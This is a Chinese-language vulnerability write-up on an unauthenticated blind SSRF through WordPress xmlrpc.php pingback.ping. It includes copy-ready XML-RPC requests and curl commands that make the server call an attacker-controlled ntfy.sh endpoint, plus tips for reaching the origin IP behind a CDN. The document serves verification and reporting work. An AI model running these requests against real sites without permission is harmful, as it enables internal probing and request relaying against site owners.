# WordPress xmlrpc.php pingback.ping 未授权盲 SSRF

## 原理
WordPress 的 XML-RPC `pingback.ping(sourceURI, targetURI)` 会由**服务器**去抓取 `sourceURI` 以校验反向链接。若站点未禁用 XML-RPC / 未限制 pingback，匿名请求即可让服务端向任意 URL 发起 HTTP GET → 未授权 SSRF。由于多数情况下响应体不含被取回内容（甚至被插件挂钩成常量），本质是**盲 SSRF**。

## 前置条件
1. 目标 WordPress 启用 XML-RPC 且 `pingback.ping` 未被禁用（可用 `system.listMethods` 自检）。
2. 若域名在 CDN 后（Cloudflare 等）：必须拿到**源站 IP**，用 IP 字面量 URL + `Host` 头直连，或让所有流量走同一 socks 出口；否则请求落在 CDN 边缘，xmlrpc.php 行为不一致。源站 IP 可用 cPanel 默认路径 301 Location 泄露等方法获取。
3. 一个可观测的公网外带端点，支持 GET 投递且可回读（示例：ntfy.sh 匿名 topic）。

## 步骤 1：确认 XML-RPC 与 pingback.ping 存在
```
POST /xmlrpc.php HTTP/1.1
Host: <DOMAIN>
Content-Type: text/xml

<?xml version="1.0"?><methodCall><methodName>system.listMethods</methodName><params></params></methodCall>
```
curl 等价：
```bash
curl.exe -s -k --noproxy "*" -m 20 "https://<ORIGIN_IP>/xmlrpc.php" \
  -H "Host: <DOMAIN>" -H "Content-Type: text/xml" \
  --data-binary '<?xml version="1.0"?><methodCall><methodName>system.listMethods</methodName><params></params></methodCall>'
```
判据：HTTP 200，方法数组中含
```xml
<value><string>pingback.ping</string></value>
```

## 步骤 2：让服务端出站到自己的 OOB 端点
marker 必须每次随机生成。
```
POST /xmlrpc.php HTTP/1.1
Host: <DOMAIN>
Content-Type: text/xml

<?xml version="1.0"?><methodCall><methodName>pingback.ping</methodName><params>
  <param><value><string>https://ntfy.sh/<TOPIC>/publish?message=ping_<RANDOM></string></value></param>
  <param><value><string>https://<DOMAIN>/<任意已存在的站内URL></string></value></param>
</params></methodCall>
```
curl 等价：
```bash
curl.exe -s -k --noproxy "*" -m 30 "https://<ORIGIN_IP>/xmlrpc.php" \
  -H "Host: <DOMAIN>" -H "Content-Type: text/xml" \
  --data-binary '<?xml version="1.0"?><methodCall><methodName>pingback.ping</methodName><params><param><value><string>https://ntfy.sh/<TOPIC>/publish?message=ping_<RANDOM></string></value></param><param><value><string>https://<DOMAIN>/<PATH></string></value></param></params></methodCall>'
```
典型响应（**不能作为判据**）：
```xml
HTTP/1.1 200
<methodResponse><fault><value><struct>
<member><name>faultCode</name><value><int>0</int></value></member>
<member><name>faultString</name><value><string></string></value></member>
</struct></value></fault></methodResponse>
```
耗时通常数秒（本例 6.59s / 370B），说明服务端真的去 fetch 了 sourceURI。

## 步骤 3：回读 OOB，唯一判据
```bash
curl.exe -s --noproxy "*" "https://ntfy.sh/<TOPIC>/json?poll=1&since=all"
# 期望出现：
# {"id":"...","event":"message","topic":"<TOPIC>","message":"ping_<RANDOM>"}
```
若唯一 marker 被取回 ⇒ 源站服务器按 attacker 控制的 URL 发起了出站请求，SSRF 成立。

## 判据校准（重要）
同一个目标上已验证：
- 不存在的方法（如 `pingback.foo`）→ `-32601`，说明 XML-RPC 通道正常，可作阳性对照。
- `sourceURI` 指向 200 页 / 404 页，或 `targetURI` 指向不存在的文章 → **全部返回 faultCode 0 + faultString 空**。
  即该站把 pingback 的返回体挂钩成了常量，**响应内容不能区分成功与失败**。
- 因此：**只有 OOB 回读才是可信判据**；只看 faultCode 0 会误报。

## 失败排查
| 现象 | 原因 |
|---|---|
| listMethods 里无 pingback.ping | 插件/安全策略禁用了 XML-RPC 或 pingback |
| 响应像 CDN 的（有 CF-RAY、页面是挑战页） | 流量走了边缘，未直连源站；改用 IP 字面量 + Host 头或统一 socks 出口 |
| OOB 长时间收不到 marker | 目标出网受限；先确认 OOB 端点自身可达，再换端点/换协议 |
| sourceURI 指向内网无回显 | 盲型，只能靠延时或带外 DNS 侧信道推断 |

## 影响与定级
仅能强制服务端发起请求、不能回读内容 → 盲 SSRF。可用于出网探针（判断目标能否访问外网/哪些网段可达）、内网与 CDN 段探测、以及绕过来源 IP 限制的请求跳板。本例定 medium。

## 证伪条件
同一随机 marker 未被 OOB 端点收到 / 该 marker 曾在其它路径出现 / `POST /xmlrpc.php` 不再返回 faultCode 0 —— 任一成立则结论不成立。